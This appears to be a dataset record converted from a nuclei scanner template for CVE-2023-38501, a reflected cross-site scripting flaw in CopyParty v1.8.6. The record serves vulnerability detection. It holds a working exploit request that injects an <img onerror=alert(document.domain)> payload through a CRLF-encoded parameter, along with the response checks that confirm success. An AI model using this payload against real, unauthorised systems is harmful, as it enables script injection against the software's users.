# Slot: 9ba69a56dabed2e9
## Domain
security/nuclei/medium

## Invariant
CopyParty v1.8.6 - Cross Site Scripting

## Context
tags: cve, cve2023, packetstorm, copyparty, xss, oss, copyparty_project, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2023/CVE-2023-38501.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/?k304=y%0D%0A%0D%0A%3Cimg+src%3Dcopyparty+onerror%3Dalert(document.domain)%3E']

## Gate
- dsl part=body values=['status_code == 200', 'contains(content_type, "text/html")', 'contains_all(body, "<img src=copyparty onerror=alert(document.domain)>","\\">go to")'] cond=and

## Embedding
3d348RH1/QjxDAr5GQf/B/8ME/kLBg3u7gv75vXOEPPy9hoR9wMFHBIL9wTw6fwGDwUO+/EEAvcPDf/98P3THRYaAPrwBfER9iILHfn1AvLi/Qj6/wUHExvrAPYf/+MKFf73f/MC+/4b8OTmAgL+AR/oEO3zBf8FAgMN9gAJ/Bj4DvsJ/w4CBwD7DfgIBvn0+Rn0Fv7qAxbp+PQOCwf/EBb3/C4H0AMZ///z+QHv8vb8DP4EAv3tGwP7+vkREgDy9v8DCwH2EuAiGgf51fEF5gMT9PwK/+EI/RQeDtcM7438+Af09/36AwgrDgDf/AYL6P0D+/PnARD9LAsG/Q0IC9D/DgQJ+gXt+gDjAgH5+Qf9AQv5CQX/9gYJ/hX48u0I+gzpGAH/Hv8ECxHsB/oTDgIEBf0G6QAZ/Pfq6fcaBaECEBH4/Bbf6A4LEAD8BBwb+QMD9/s+CwAA+hv6AOEABP/4EP0CCfTpBuf6/PID+Ar3AgXu8w8DBfb9AhT3CBfu

## Metadata
- source: marked
- severity: medium
